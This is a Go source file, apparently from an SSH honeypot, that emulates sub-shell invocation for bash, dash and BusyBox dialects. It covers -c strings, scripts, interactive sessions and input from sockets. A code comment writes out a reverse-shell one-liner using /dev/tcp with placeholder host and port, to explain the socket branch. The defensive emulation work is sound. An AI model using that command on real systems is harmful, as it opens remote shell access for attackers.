package shell

import (
	"bytes"
	"context"
	"io"
	"maps"
	"path"
	"slices"
	"strings"

	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

func runSubShell(ctx context.Context, proc *Proc, dialect Dialect, banner string) int {
	if proc.Sh.depth >= maxDepth {
		proc.Errorf("%s: maximum recursion depth exceeded", path.Base(proc.Args[0]))
		return 1
	}
	child := proc.Sh.sub(true)
	child.Status = 0
	child.Dialect = dialect
	child.ultrixSh5 = path.Base(proc.Path) == "sh5"
	child.depth = proc.Sh.depth + 1
	child.Stdin, child.Stdout, child.Stderr = proc.Stdin, proc.Stdout, proc.Stderr
	child.initialEnviron = procEnviron(proc.Env)
	child.Vars = maps.Clone(proc.Env)
	if child.Vars == nil {
		child.Vars = make(map[string]string)
	}
	child.Export = make(map[string]bool)
	for k := range proc.Env {
		child.Export[k] = true
	}
	if child.Vars["IFS"] == "" {
		child.Vars["IFS"] = " \t\n"
	}
	child.PID, child.owner, child.ancestors = proc.PID, "", proc.Sh.lineage()
	child.History, child.historyNew = nil, 0
	child.Params = []string{proc.Args[0]} // as invoked: sh, or /bin/sh
	child.lineBase, child.lineno, child.interactive, child.cmdString, child.script = 0, 0, false, false, false
	child.fromStdin = false
	child.SetBash(proc.Sh.Bash, proc.Sh.programPath(proc.Args[0]))
	defer child.closeSockets(proc.Sh.sockets)

	args := proc.Args[1:]
	interactive := false // -i
	stdinScript := false // -s: the script is stdin, and the operands its arguments
	for len(args) > 0 && strings.HasPrefix(args[0], "-") && args[0] != "-c" {
		if args[0] == "--" {
			args = args[1:]
			break
		}
		if args[0] == "--version" && dialect == DialectBash && child.Bash.Version != "" {
			printf(proc.Stdout, "%s", child.Bash.versionText())
			return 0
		}
		if !strings.HasPrefix(args[0], "--") {
			interactive = interactive || strings.ContainsRune(args[0], 'i')
			stdinScript = stdinScript || strings.ContainsRune(args[0], 's')
		}
		args = args[1:]
	}
	if stdinScript {
		child.Params = append(child.Params, args...)
	}
	childPrompt := func(cur *Shell) string {
		if v := cur.Vars["PS1"]; v != "" {
			return v
		}
		if cur.posixMode() {
			return `\s-\v\$ ` // bash as sh reads no rc file, so keeps its default
		}
		if dialect == DialectBash {
			if proc.Sh.promptFn != nil {
				return proc.Sh.promptFn(cur)
			}
			return `\s-\v\$ `
		}
		if dialect == DialectBusyBox && proc.Sh.Dialect == dialect && proc.Sh.promptFn != nil {
			return proc.Sh.promptFn(cur) // the same build, so the same prompt
		}
		if cur.FS.Superuser() {
			return "# "
		}
		return "$ "
	}
	var src string
	switch {
	case len(args) > 0 && args[0] == "-c":
		if len(args) < 2 {
			proc.Errorf("%s: -c: option requires an argument", child.Params[0])
			return 2
		}
		src = args[1]
		if len(args) > 2 {
			child.Params = slices.Clone(args[2:])
		}
		child.startCmdString()
	case len(args) > 0 && !stdinScript:
		data, err := child.FS.ReadFile(proc.Abs(args[0]))
		if err != nil {
			if dialect == DialectBash {
				proc.Errorf("%s: %s: No such file or directory", child.Params[0], args[0])
				return 127
			}
			proc.Errorf("%s: %s: cannot open", child.Params[0], args[0])
			return 1
		}
		src = trimBinaryPayload(data)
		child.Params = slices.Clone(args)
		child.script = true
	case proc.Terminal() && proc.Stdin == proc.Sh.Stdin:
		if banner != "" {
			proc.Printf("%s", banner)
		}
		if proc.Sh.flushCommand != nil {
			proc.Sh.flushCommand()
		}
		child.TTY = proc.Sh.TTY
		if proc.Sh.ttyOut != nil {
			child.Stdout = proc.Sh.ttyOut
		}
		if proc.Sh.ttyErr != nil {
			child.Stderr = proc.Sh.ttyErr
		}
		return child.RunInteractive(ctx, nil, childPrompt)
	case isSocket(proc.Stdin), isScriptInput(proc.Stdin):
		// A reverse shell, such as bash -i >& /dev/tcp/HOST/PORT 0>&1, or
		// one started from another that reads its commands as they arrive.
		var prompt func(*Shell) string
		if interactive {
			switch dialect {
			case DialectBash:
				printf(child.Stderr, "%s: cannot set terminal process group (%d): Inappropriate ioctl for device\n%s: no job control in this shell\n",
					child.Params[0], proc.Sh.PID, child.Params[0])
			case DialectDash:
				printf(child.Stderr, "%s: 0: can't access tty; job control turned off\n", child.Params[0])
			default:
			}
			prompt = childPrompt
		}
		child.steps = proc.Sh.steps
		record := isScriptInput(proc.Stdin)
		if record && proc.Sh.flushCommand != nil {
			proc.Sh.flushCommand()
		}
		child.runStream(ctx, proc.Stdin, prompt, record)
		proc.Sh.steps = child.steps
		return child.Status
	default:
		data, err := io.ReadAll(io.LimitReader(proc.Stdin, vfs.MaxBytes))
		if err != nil {
			return 1
		}
		src = trimBinaryPayload(data)
	}
	child.steps = proc.Sh.steps
	child.eval(ctx, src, fds{in: child.Stdin, out: child.Stdout, err: child.Stderr})
	proc.Sh.steps = child.steps
	return child.Status
}

// trimBinaryPayload strips any trailing binary archive (such as a Makeself or
// shar gzip/tar payload appended after `exit $res`) starting at the line that
// contains the first NUL byte. The full file stays intact on VFS so commands
// like `head`/`dd`/`tail` invoked by the script read the complete payload.
func trimBinaryPayload(data []byte) string {
	head, _, found := bytes.Cut(data, []byte{0})
	if !found {
		return string(data)
	}
	cut := bytes.LastIndexByte(head, '\n')
	if cut < 0 {
		return string(head)
	}
	return string(head[:cut+1])
}
